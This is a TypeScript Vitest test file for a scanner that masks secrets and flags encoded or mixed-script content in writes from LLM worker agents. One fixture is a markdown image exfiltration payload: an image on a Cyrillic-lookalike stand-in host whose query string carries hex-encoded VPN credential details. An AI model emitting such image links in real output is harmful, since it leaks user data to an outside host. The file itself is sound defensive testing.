/**
 * Round 9 (Auditor r8 L1 / TW r8 LOW-1): a write that both masks a secret and leaves an
 * unsanitisable reversal remainder must not be labelled `write_neutralized`. The honest label is
 * `write_allowed_unsanitised` (the remainder is stored as written). Documentation-range hosts and
 * synthetic key shapes only; no live credentials.
 */
import { describe, expect, it } from 'vitest';
import { scanText } from '../governance/board-scanner.js';
import { BoardAuthority } from '../investigation/principals.js';
import { ScpBoardGate, type BoardGateEvent } from '../investigation/scp-gate.js';

const AUTH = new BoardAuthority();
const worker = AUTH.worker('worker-a');
const write = (text: string) => ({ sink: 'state' as const, missionId: 'mission-1', kind: 'fact' as const, author: 'worker-a', principal: worker, origin: 'llm_worker' as const, text });

const run = async (text: string) => {
  const events: BoardGateEvent[] = [];
  const gate = new ScpBoardGate({ onEvent: (e) => events.push(e), writesPerAuthorPerMinute: 1e9, operatorWritesPerMinute: 1e9, maxInFlightWrites: 1e9 });
  const v = await gate.inspectWrite(write(text));
  return { v, events: events.filter((e) => e.sink === 'state' && e.type.startsWith('write_')) };
};

/** Same hex of a short board phrase used in the r7/r8 fail-closed and label tests. */
const HEX = '76706e20637265647320626f6172642066696e64696e6773';
/** TW r8:mix1, reconstructed with a synthetic test-key shape (sk_test_ + 20 zeros), not a live secret. */
const MIX1 = `key sk_test_${'0'.repeat(20)} and blob ${HEX}`;
/** TW aud6_A13 / corpus aud:A13 shape: mixed-script host (Cyrillic lookalikes) plus an encoded query blob. */
const A13 = '![m](https://\u0455\u0456nk.example.invalid/p.gif?d=76706e206372656473206f7073202f20486172626f722132303236206a756d7020686f7374203139382e35312e3130302e37)';
const A13_HEX = '76706e206372656473206f7073202f20486172626f722132303236206a756d7020686f7374203139382e35312e3130302e37';

describe('r9: mixed mask + unsanitisable remainder is write_allowed_unsanitised', () => {
  it('TW r8:mix1: the test key is masked, the hex blob is stored as written, label is unsanitised', async () => {
    expect(scanText(MIX1).tier).toBe('reversal');
    expect(scanText(MIX1).rules).toContain('encoding_block');
    const { v, events } = await run(MIX1);
    expect(v.action).toBe('allow');
    const stored = (v as { text: string }).text;
    expect(stored).not.toBe(MIX1);
    expect(stored).toContain('[REDACTED_API_KEY]');
    expect(stored).not.toMatch(/sk_test_/);
    expect(stored).toContain(HEX);
    expect(scanText(stored).tier).toBe('reversal');
    expect(scanText(stored).rules).toContain('encoding_block');
    expect(events.map((e) => e.type)).toEqual(['write_allowed_unsanitised']);
    expect(events[0].rules).toContain('encoding_block');
  });

  it('aud6_A13: the encoded value is masked, the mixed-script host remains, label is unsanitised', async () => {
    const scan = scanText(A13);
    expect(scan.tier).toBe('reversal');
    expect(scan.rules).toContain('script_mixing');
    const { v, events } = await run(A13);
    expect(v.action).toBe('allow');
    const stored = (v as { text: string }).text;
    expect(stored).not.toBe(A13);
    expect(stored).toContain('[REDACTED_ENCODED]');
    expect(stored).not.toContain(A13_HEX);
    // Round 10, URL policy (c): the carrier is also defanged; the mixed-script host remains, dots wrapped.
    expect(stored).toContain('\u0455\u0456nk[.]example[.]invalid');
    expect(stored).toContain('hxxps[:]//');
    expect(scanText(stored).tier).toBe('reversal');
    expect(scanText(stored).rules).toContain('script_mixing');
    expect(events.map((e) => e.type)).toEqual(['write_allowed_unsanitised']);
    expect(events[0].rules).toContain('script_mixing');
    expect(events[0].rules).toContain('url_defanged');
  });

  it('the same hex blob alone (no secret) is still write_allowed_unsanitised and verbatim', async () => {
    const t = `blob ${HEX}`;
    const { v, events } = await run(t);
    expect(v).toEqual({ action: 'allow', text: t });
    expect(events.map((e) => e.type)).toEqual(['write_allowed_unsanitised']);
  });

  it('a masked secret with no reversal remainder stays write_neutralized', async () => {
    const t = `note: key sk_test_${'0'.repeat(20)} was rotated`;
    const { v, events } = await run(t);
    expect(v.action).toBe('allow');
    const stored = (v as { text: string }).text;
    expect(stored).toContain('[REDACTED_API_KEY]');
    expect(stored).not.toBe(t);
    expect(scanText(stored).tier).not.toBe('reversal');
    expect(events.map((e) => e.type)).toEqual(['write_neutralized']);
  });
});
